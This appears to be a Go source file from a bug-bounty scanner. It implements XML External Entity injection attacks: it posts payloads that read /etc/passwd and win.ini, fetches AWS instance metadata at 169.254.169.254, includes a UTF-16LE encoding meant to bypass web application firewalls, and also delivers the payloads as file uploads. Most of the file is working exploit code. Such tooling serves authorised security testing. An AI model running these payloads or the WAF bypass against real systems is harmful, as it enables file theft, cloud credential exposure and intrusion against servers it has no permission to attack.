// Package xxe tests for XML External Entity injection: an endpoint
// that parses attacker-supplied XML with external entity resolution
// enabled lets a `<!DOCTYPE ... SYSTEM "...">` entity read arbitrary
// local files (classic XXE) or make the server issue its own outbound
// request (XXE-to-SSRF, including straight to cloud instance metadata
// -- one of the highest-impact XXE outcomes in practice).
//
// bbtool doesn't reliably know in advance which endpoints parse XML
// (unlike a documented REST/GraphQL API, there's usually no visible
// signal on a normal HTML page) -- so this simply POSTs a real XML
// body with Content-Type: application/xml/text/xml to a candidate
// endpoint (a form's own action URL, or the bare page URL for a
// documented API endpoint) regardless of that endpoint's own declared
// method/encoding. Many real APIs (SOAP and REST alike, especially
// older enterprise ones) accept XML as an alternate format even when
// the visible frontend never sends it, so this is itself the
// discovery step, not just the exploit step. One payload also tries a
// UTF-16LE-encoded body (see utf16LEBytes) -- a real, historically
// effective WAF-bypass encoding for exactly this class of bug, since a
// WAF that pattern-matches the raw ASCII "DOCTYPE"/"ENTITY"/"SYSTEM"
// keywords never sees them once every character is 2 bytes wide, while
// a real XML parser still decodes and resolves it correctly.
//
// Blind/out-of-band XXE confirmation (see blindoob.go) is also
// attempted, via the same internal/oob.Confirmer every other
// OOB-requiring technique in this project (`ssrf`, `log4shell`,
// `wpxmlrpc`) already uses -- PortSwigger's own documented "detecting
// blind XXE using out-of-band (OOB) techniques" shape: a general entity
// whose SYSTEM identifier points directly at a real, externally-
// observable callback host, which a real XML parser resolves the
// moment it parses the document regardless of whether any of the
// content ever reaches the client. Only attempted when a confirmer is
// actually configured (no Burp Collaborator running is the common
// case, and means zero behavior change), and only after every
// content-based payload above has already failed to confirm anything.
// Also not attempted: the "billion laughs" XML
// entity-expansion DoS -- destructive and out of this project's scope
// by the same reasoning every other DoS-shaped technique here is kept
// to safe, bounded probes (see `graphqlscan`'s DoS checks for the
// pattern this deliberately does NOT extend to XXE).
package xxe

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"path/filepath"
	"regexp"
	"strings"
	"time"
	"unicode/utf16"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/modules/ssrf"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityCritical = "critical"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// windowsIniFontsRe and windowsIniHeaderRe are checked TOGETHER (see
// looksLikeWinIni below), not as alternatives -- a real win.ini always
// has both the "[fonts]" section header and the "for 16-bit app
// support" comment line, but either ONE alone is weak: a markdown-style
// reference link or a documentation heading literally reading
// "[Fonts]" could false-match on that one alone.
var windowsIniFontsRe = regexp.MustCompile(`(?i)\[fonts\]`)
var windowsIniHeaderRe = regexp.MustCompile(`(?i)for 16-bit app support`)

func looksLikeWinIni(body string) bool {
	return windowsIniFontsRe.MatchString(body) && windowsIniHeaderRe.MatchString(body)
}

// awsMetadataRe matches AWS instance metadata's own unmistakable field
// names -- reuses ssrf/metadata.go's own AWSMetadataRe directly (a
// hand-maintained duplicate copy here had drifted out of sync with it
// TWICE already: once in 2026-09-08 with a stale "accountId" alternate,
// then again as of 2026-09-22 with a stale "iam/security-credentials"
// alternate ssrf's own copy had already dropped, since that's a literal
// substring of ssrf's own AWS payload URL and can false-positive from
// pure reflection with zero real metadata leakage). Importing the same
// var closes that drift risk structurally instead of by convention.
var awsMetadataRe = ssrf.AWSMetadataRe

type xxePayload struct {
	name    string
	body    func() string
	matches func(body string) bool
}

func fileReadPayloads() []xxePayload {
	return []xxePayload{
		{
			name: "Linux /etc/passwd via SYSTEM file://",
			body: func() string {
				return `<?xml version="1.0" encoding="UTF-8"?>` +
					`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` +
					`<foo>&xxe;</foo>`
			},
			matches: httpcheck.LooksLikeLinuxPasswdFile,
		},
		{
			name: "Windows win.ini via SYSTEM file://",
			body: func() string {
				return `<?xml version="1.0" encoding="UTF-8"?>` +
					`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>` +
					`<foo>&xxe;</foo>`
			},
			matches: looksLikeWinIni,
		},
		{
			name: "AWS instance metadata via SYSTEM http://",
			body: func() string {
				return `<?xml version="1.0" encoding="UTF-8"?>` +
					`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>` +
					`<foo>&xxe;</foo>`
			},
			matches: awsMetadataRe.MatchString,
		},
		{
			// A WAF that only pattern-matches the raw ASCII bytes of
			// "DOCTYPE"/"ENTITY"/"SYSTEM" in a request body never sees
			// those keywords here -- they're UTF-16LE-encoded (2 bytes
			// per character, each padded with a null byte), which
			// breaks any ASCII/UTF-8 substring match. A real XML
			// parser still parses this correctly: it honors the
			// declared encoding="UTF-16" and the leading UTF-16LE BOM,
			// decodes the whole body, and resolves the entity exactly
			// as it would for the plain-UTF-8 variant above. A real,
			// historically effective XXE WAF-bypass technique
			// (PortSwigger's XXE cheatsheet documents the UTF-7/
			// UTF-16 encoding-based bypass class this belongs to), not
			// something invented for this check.
			name: "Linux /etc/passwd via SYSTEM file:// (UTF-16LE body, WAF-bypass encoding)",
			body: func() string {
				payload := `<?xml version="1.0" encoding="UTF-16"?>` +
					`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` +
					`<foo>&xxe;</foo>`
				return utf16LEBytes(payload)
			},
			matches: httpcheck.LooksLikeLinuxPasswdFile,
		},
	}
}

// utf16LEBytes encodes s as UTF-16LE with a leading byte-order mark,
// returned as a Go string carrying those raw bytes verbatim (a Go
// string is just a byte sequence -- this never needs to be valid
// UTF-8, and strings.NewReader/http.NewRequestWithContext send it
// over the wire exactly as given).
func utf16LEBytes(s string) string {
	units := utf16.Encode([]rune(s))
	buf := make([]byte, 2+2*len(units))
	buf[0], buf[1] = 0xFF, 0xFE // UTF-16LE BOM
	for i, u := range units {
		buf[2+2*i] = byte(u)
		buf[2+2*i+1] = byte(u >> 8)
	}
	return string(buf)
}

// contentTypes tried per payload, since which one a target's XML
// parser is actually wired to depends on the framework -- some only
// accept the more specific "text/xml", others only "application/xml".
var contentTypes = []string{"application/xml", "text/xml"}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: 15 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport)}
}

// Test POSTs each fileReadPayloads entry (under each contentTypes
// value) to targetURL, stopping at the first response whose body
// contains that payload's real, unmistakable content signature. If none
// of them confirm anything and confirmer is non-nil, falls back to the
// blind/OOB technique in blindoob.go -- see its own doc comment.
func Test(ctx context.Context, client *http.Client, targetURL string, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if client == nil {
		client = newClient(ctx)
	}
	for _, payload := range fileReadPayloads() {
		for _, ct := range contentTypes {
			if ctx.Err() != nil {
				return nil
			}
			body := payload.body()
			if onAttempt != nil {
				onAttempt("trying XXE payload (" + payload.name + ", " + ct + ") at " + targetURL)
			}
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, targetURL, strings.NewReader(body))
			if err != nil {
				continue
			}
			req.Header.Set("Content-Type", ct)
			rawReq := rawreq.Capture(req)
			resp, err := client.Do(req)
			if err != nil {
				continue
			}
			respBody := readBody(resp)
			resp.Body.Close()
			if resp.StatusCode < 200 || resp.StatusCode >= 300 || !payload.matches(respBody) {
				continue
			}
			return []Finding{{
				Title:    "XML External Entity (XXE) injection confirmed: " + payload.name,
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Posting a real XML body with Content-Type: %s (a DOCTYPE declaring an external "+
					"entity via %s) to %s returned that entity's real, unmistakable content -- the server's XML parser "+
					"resolves external entities, letting an attacker read arbitrary local files the server process can "+
					"access, or make the server issue its own outbound requests (including to cloud instance metadata, "+
					"as this exact payload variant tests).",
					ct, payload.name, targetURL),
				Evidence: truncate(respBody, 500),
				URL:      targetURL, RawRequest: rawReq,
			}}
		}
	}
	if f := testBlindOOB(ctx, client, targetURL, confirmer, onAttempt); f != nil {
		return []Finding{*f}
	}
	return nil
}

// TestMultipartUpload is Test's multipart/file-upload counterpart --
// the SAME fileReadPayloads (see its own doc comment for each
// technique), delivered as the uploaded FILE's own content instead of
// a raw XML request body, alongside every OTHER field from the
// original captured submission resubmitted at its real captured value
// unchanged (see apischema.MultipartUpload's own doc comment for why:
// a form with another required field -- a complaint's "message", say
// -- would otherwise have the whole submission rejected before ever
// reaching whatever parses the uploaded file, which is exactly the
// real, live-caught gap this closes -- see this package's own
// `uploadtest`-adjacent coverage work, 2026-10-08). Tries the
// original captured filename's own extension first (an app that
// gates on extension, not declared Content-Type, still accepts it),
// then plain ".xml" as a fallback.
func TestMultipartUpload(ctx context.Context, client *http.Client, targetURL, method string, upload apischema.MultipartUpload, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if client == nil {
		client = newClient(ctx)
	}
	if method == "" {
		method = http.MethodPost
	}
	fileFieldName, originalFilename, otherFields := upload.FileFieldName, upload.OriginalFilename, upload.OtherFields

	candidateNames := []string{"payload.xml"}
	if ext := filepath.Ext(originalFilename); ext != "" && !strings.EqualFold(ext, ".xml") {
		candidateNames = append(candidateNames, "payload"+ext)
	}

	for _, payload := range fileReadPayloads() {
		for _, filename := range candidateNames {
			if ctx.Err() != nil {
				return nil
			}
			var buf bytes.Buffer
			w := multipart.NewWriter(&buf)
			for name, val := range otherFields {
				_ = w.WriteField(name, val)
			}
			fw, err := w.CreateFormFile(fileFieldName, filename)
			if err != nil {
				continue
			}
			_, _ = fw.Write([]byte(payload.body()))
			_ = w.Close()

			if onAttempt != nil {
				onAttempt("trying XXE-via-file-upload payload (" + payload.name + ", filename " + filename + ") at " + targetURL)
			}
			req, err := http.NewRequestWithContext(ctx, method, targetURL, bytes.NewReader(buf.Bytes()))
			if err != nil {
				continue
			}
			req.Header.Set("Content-Type", w.FormDataContentType())
			rawReq := rawreq.Capture(req)
			resp, err := client.Do(req)
			if err != nil {
				continue
			}
			respBody := readBody(resp)
			resp.Body.Close()
			if resp.StatusCode < 200 || resp.StatusCode >= 300 || !payload.matches(respBody) {
				continue
			}
			return []Finding{{
				Title:    "XML External Entity (XXE) injection confirmed via file upload: " + payload.name,
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Uploading a file named %q (replacing a real, already-captured form submission's own upload field %q, every OTHER field resubmitted at its real captured value unchanged) whose content is a DOCTYPE declaring an external entity via %s to %s returned that entity's real, unmistakable content -- the server parses the uploaded file as XML with external entity resolution enabled, letting an attacker read arbitrary local files the server process can access, or make the server issue its own outbound requests.",
					filename, fileFieldName, payload.name, targetURL),
				Evidence: truncate(respBody, 500),
				URL:      targetURL, RawRequest: rawReq,
			}}
		}
	}
	if f := testBlindOOBMultipart(ctx, client, targetURL, method, upload, confirmer, onAttempt); f != nil {
		return []Finding{*f}
	}
	return nil
}

func readBody(resp *http.Response) string {
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return ""
	}
	return string(body)
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "... (truncated)"
}
